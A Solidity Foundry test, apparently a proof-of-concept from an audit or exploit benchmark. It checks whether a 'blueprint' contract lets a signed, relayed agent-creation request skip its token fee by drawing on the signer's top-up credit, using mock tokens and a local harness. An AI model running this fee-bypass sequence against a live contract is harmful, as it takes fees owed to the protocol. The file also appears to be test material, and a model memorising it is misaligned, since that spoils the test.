// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L04_r1 is ExhibitHarness {
    uint256 constant SIGNER_PK = 0xA11CE;
    address signer;
    address relayer;
    address feeWallet;

    function exploit() internal override {
        signer = vm.addr(SIGNER_PK);
        relayer = address(0xB0B);
        feeWallet = blueprint.feeCollectionWalletAddress();

        _victim(feeWallet);
        _attacker(signer);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _setup();

        // Attacker funds signer with exactly enough for top-up + creation
        mockToken.mint(signer, 200e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), 200e18);

        // Signer tops up 100e18 -> userTopUpMp[signer][token] = 100e18
        vm.prank(signer);
        blueprint.userTopUp(address(mockToken), 100e18);

        // Signer signs a createAgentWithTokenWithSig message
        bytes32 pid = keccak256("proj-l04");
        string memory proposal = "base64proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Relayer submits the signed request
        vm.prank(relayer);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        // Harmful outcome: creation was free because the top-up credit covered the fee.
        // If the vulnerability existed, signer would still hold 100e18.
        assertEq(mockToken.balanceOf(signer), 100e18, "creation was not free");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }
}
